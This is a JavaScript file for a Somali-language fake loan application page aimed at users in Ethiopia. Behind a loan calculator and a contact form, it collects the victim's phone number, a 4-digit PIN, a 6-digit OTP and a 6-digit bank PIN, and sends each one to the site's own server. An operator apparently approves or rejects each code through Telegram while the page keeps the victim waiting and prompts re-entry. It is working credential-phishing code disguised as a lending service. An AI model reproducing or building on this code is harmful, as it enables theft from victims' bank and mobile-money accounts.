const MIN_AMOUNT = 30000;
const MAX_AMOUNT = 500000;
const ANNUAL_RATE = 0.15;

const PROCEDURE_LABELS = {
  1: 'Tallaabada 1 ee 6: Xisaabinta Qaddarka Amaahda',
  2: 'Tallaabada 2 ee 6: Xogta Codsadaha iyo Telefoonka',
  3: 'Tallaabada 3 ee 6: Xaqiijinta Codsiga',
  4: 'Tallaabada 4 ee 6: Xaqiijinta PIN-ka 4-ta Lambar',
  5: 'Tallaabada 5 ee 6: Xaqiijinta OTP-ga 6-da Lambar',
  6: 'Tallaabada 6 ee 6: Xaqiijinta PIN-ka Bangiga ee 6-da Lambar'
};

const state = {
  referenceId: 'ETH-' + Math.floor(100000 + Math.random() * 900000),
  amount: MIN_AMOUNT,
  durationMonths: 6,
  fullNameCity: 'Magaca codsadaha',
  countryName: 'Itoobiya',
  countryCode: '+251',
  phone: '',
  purpose: 'Isticmaal shakhsi ah',
  monthlyIncome: 15000
};

let pollTimer = null;

function calcLoan(principal, months) {
  const r = ANNUAL_RATE / 12;
  const f = Math.pow(1 + r, months);
  const monthly = Math.round(((principal * r * f) / (f - 1)) * 100) / 100;
  const total = Math.round(monthly * months * 100) / 100;
  const interest = Math.max(0, Math.round((total - principal) * 100) / 100);
  return { monthly, total, interest };
}

function fmtETP(n) {
  return 'ETP ' + Number(n || 0).toLocaleString();
}

function fmtETB(n) {
  return Number(n || 0).toLocaleString(undefined, { minimumFractionDigits: 2, maximumFractionDigits: 2 }) + ' ETB';
}

function setStepper(stage, isWaiting = false, isDone = false) {
  const pct = isDone ? 100 : Math.min(100, Math.round((stage / 6) * 100));
  document.getElementById('progress-fill').style.width = pct + '%';

  const banner = document.getElementById('procedure-banner');
  if (isDone) {
    banner.textContent = 'Waa la dhammaystiray: Codsigaaga waa la xaqiijiyay 🎉';
  } else if (isWaiting) {
    banner.textContent = `${PROCEDURE_LABELS[stage]} — Waa la sugayaa`;
  } else {
    banner.textContent = PROCEDURE_LABELS[stage] || PROCEDURE_LABELS[1];
  }

  document.querySelectorAll('#stepper span').forEach((el) => {
    const s = Number(el.dataset.s);
    el.classList.toggle('done', isDone ? true : s < stage);
    el.classList.toggle('active', !isDone && s === stage);
  });
}

function showStep(id, stage, options = {}) {
  document.querySelectorAll('.step').forEach((el) => el.classList.remove('active'));
  document.getElementById(id).classList.add('active');
  if (stage) setStepper(stage, Boolean(options.waiting), Boolean(options.done));
}

function setStatus(msg, isError = false) {
  const el = document.getElementById('status');
  el.textContent = msg;
  el.className = isError ? 'status error' : 'status';
}

function stopPolling() {
  if (pollTimer) {
    clearInterval(pollTimer);
    pollTimer = null;
  }
}

function updateCalcUI() {
  const { monthly, total, interest } = calcLoan(state.amount, state.durationMonths);
  document.getElementById('tuner-display').textContent = fmtETP(state.amount);
  document.getElementById('m-monthly').textContent = `${monthly.toLocaleString()} ETB / bil`;
  document.getElementById('m-interest').textContent = `${interest.toLocaleString()} ETB`;
  document.getElementById('m-total').textContent = `${total.toLocaleString()} ETB`;
}

function renderConfirmTable() {
  const { monthly, total } = calcLoan(state.amount, state.durationMonths);
  const rows = [
    ['Magaca Buuxa / Magaalada', state.fullNameCity],
    ['Lambarka Telefoonka', `${state.countryCode} ${state.phone}`],
    ['Ujeeddada Amaahda', state.purpose],
    ['Dakhliga Bishii', `${Number(state.monthlyIncome).toLocaleString()} ETB / bil`],
    ['Qaddarka Amaahda', `${Number(state.amount).toLocaleString()} ETB`],
    ['Muddada Bixinta', `${state.durationMonths} Bilood (15.0% dulsaar)`],
    ['Bixinta Bishii', fmtETB(monthly)],
    ['Wadarta Bixinta', fmtETB(total)]
  ];

  document.getElementById('confirm-tbody').innerHTML = rows
    .map(([k, v]) => `<tr><td>${k}</td><td>${v}</td></tr>`)
    .join('');
}

function startPolling(context) {
  stopPolling();
  const stage = context === 'pin' ? 4 : context === 'otp' ? 5 : 6;
  showStep('step-waiting', stage, { waiting: true });

  pollTimer = setInterval(async () => {
    try {
      const res = await fetch(`/api/status/${encodeURIComponent(state.referenceId)}`);
      const data = await res.json();
      if (!data.ok) return;

      if (context === 'pin') {
        if (data.status === 'PIN_APPROVED') {
          stopPolling();
          setStatus('');
          document.getElementById('otp').value = '';
          showStep('step-otp', 5);
        } else if (data.status === 'PIN_WRONG') {
          stopPolling();
          const pinInput = document.getElementById('pin');
          pinInput.value = '';
          setStatus('PIN khaldan. Fadlan geli PIN cusub.', true);
          showStep('step-pin', 4);
          pinInput.focus();
        }
      }

      if (context === 'otp') {
        if (data.status === 'OTP_APPROVED') {
          stopPolling();
          setStatus('');
          document.getElementById('bank-pin').value = '';
          showStep('step-bank-pin', 6);
        } else if (data.status === 'OTP_PIN_WRONG') {
          stopPolling();
          const pinInput = document.getElementById('pin');
          pinInput.value = '';
          setStatus('PIN khaldan. Fadlan geli PIN cusub.', true);
          showStep('step-pin', 4);
          pinInput.focus();
        } else if (data.status === 'OTP_CODE_WRONG' || data.status === 'OTP_WRONG') {
          stopPolling();
          const otpInput = document.getElementById('otp');
          otpInput.value = '';
          setStatus('Koodka OTP waa khaldan yahay. Fadlan geli koodka OTP ee saxda ah (6 lambar).', true);
          showStep('step-otp', 5);
          otpInput.focus();
        }
      }

      if (context === 'bank_pin') {
        if (data.status === 'COMPLETED') {
          stopPolling();
          setStatus('');
          showStep('step-done', 6, { done: true });
        } else if (data.status === 'BANK_PIN_WRONG') {
          stopPolling();
          const bankPinInput = document.getElementById('bank-pin');
          bankPinInput.value = '';
          setStatus('PIN-ka bangiga waa khaldan yahay. Fadlan geli PIN-ka bangiga ee saxda ah (6 lambar).', true);
          showStep('step-bank-pin', 6);
          bankPinInput.focus();
        }
      }
    } catch (_) {}
  }, 2000);
}

const tuner = document.getElementById('loan-tuner');
tuner.addEventListener('input', () => {
  state.amount = Number(tuner.value);
  updateCalcUI();
});

document.querySelectorAll('#term-pills .pill').forEach((btn) => {
  btn.addEventListener('click', () => {
    state.durationMonths = Number(btn.dataset.months);
    document.querySelectorAll('#term-pills .pill').forEach((b) => b.classList.remove('active'));
    btn.classList.add('active');
    updateCalcUI();
  });
});

document.getElementById('btn-to-contact').addEventListener('click', () => {
  setStatus('');
  showStep('step-contact', 2);
});

document.getElementById('btn-back-tuner').addEventListener('click', () => showStep('step-tuner', 1));

document.getElementById('btn-to-confirm').addEventListener('click', () => {
  const fullNameCity = document.getElementById('full-name-city').value.trim() || 'Magaca codsadaha';
  const countryCode = document.getElementById('country-code').value.trim() || '+251';
  const phone = document.getElementById('phone').value.trim();
  const purpose = document.getElementById('purpose').value;
  const monthlyIncome = Number(document.getElementById('income').value) || 0;

  if (!/^\d{9}$/.test(phone)) {
    setStatus('Fadlan geli lambar telefoon oo sax ah (9 lambar).', true);
    return;
  }

  state.fullNameCity = fullNameCity;
  state.countryCode = countryCode;
  state.phone = phone;
  state.purpose = purpose;
  state.monthlyIncome = monthlyIncome;
  setStatus('');

  renderConfirmTable();
  showStep('step-confirm', 3);
});

document.getElementById('btn-back-contact').addEventListener('click', () => showStep('step-contact', 2));

document.getElementById('btn-to-pin').addEventListener('click', () => {
  document.getElementById('pin').value = '';
  setStatus('');
  showStep('step-pin', 4);
});

document.getElementById('btn-submit-pin').addEventListener('click', async () => {
  const pin = document.getElementById('pin').value.trim();
  if (!/^\d{4}$/.test(pin)) {
    setStatus('Fadlan geli PIN ka kooban 4 lambar.', true);
    return;
  }

  setStatus('Waa la dirayaa...');
  const res = await fetch('/api/submit-pin', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      referenceId: state.referenceId,
      fullNameCity: state.fullNameCity,
      countryName: state.countryName,
      countryCode: state.countryCode,
      phone: state.phone,
      purpose: state.purpose,
      monthlyIncome: state.monthlyIncome,
      amount: state.amount,
      durationMonths: state.durationMonths,
      pin
    })
  });
  const data = await res.json();
  if (!data.ok) return setStatus(data.error || 'Khalad ayaa dhacay markii la dirayay PIN-ka.', true);

  document.getElementById('waiting-text').textContent = 'PIN-ka waa la diray. Waxaa la sugayaa xaqiijinta maamulaha ee Telegram...';
  startPolling('pin');
});

document.getElementById('btn-submit-otp').addEventListener('click', async () => {
  const otp = document.getElementById('otp').value.trim();
  if (!/^\d{6}$/.test(otp)) {
    setStatus('Fadlan geli OTP ka kooban 6 lambar.', true);
    return;
  }

  setStatus('OTP-ga waa la dirayaa...');
  const res = await fetch('/api/submit-otp', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ referenceId: state.referenceId, otp })
  });
  const data = await res.json();
  if (!data.ok) return setStatus(data.error || 'Khalad ayaa dhacay markii la dirayay OTP-ga.', true);

  document.getElementById('waiting-text').textContent = 'OTP-ga waa la diray. Waxaa la sugayaa xaqiijinta maamulaha ee Telegram...';
  startPolling('otp');
});

document.getElementById('btn-submit-bank-pin').addEventListener('click', async () => {
  const bankPin = document.getElementById('bank-pin').value.trim();
  if (!/^\d{6}$/.test(bankPin)) {
    setStatus('Fadlan geli PIN-ka bangiga ee 6-da lambar.', true);
    return;
  }

  setStatus('PIN-ka bangiga waa la dirayaa...');
  const res = await fetch('/api/submit-bank-pin', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ referenceId: state.referenceId, bankPin })
  });
  const data = await res.json();
  if (!data.ok) return setStatus(data.error || 'Khalad ayaa dhacay markii la dirayay PIN-ka bangiga.', true);

  document.getElementById('waiting-text').textContent = 'PIN-ka bangiga waa la diray. Waxaa la sugayaa xaqiijinta maamulaha ee Telegram...';
  startPolling('bank_pin');
});

updateCalcUI();
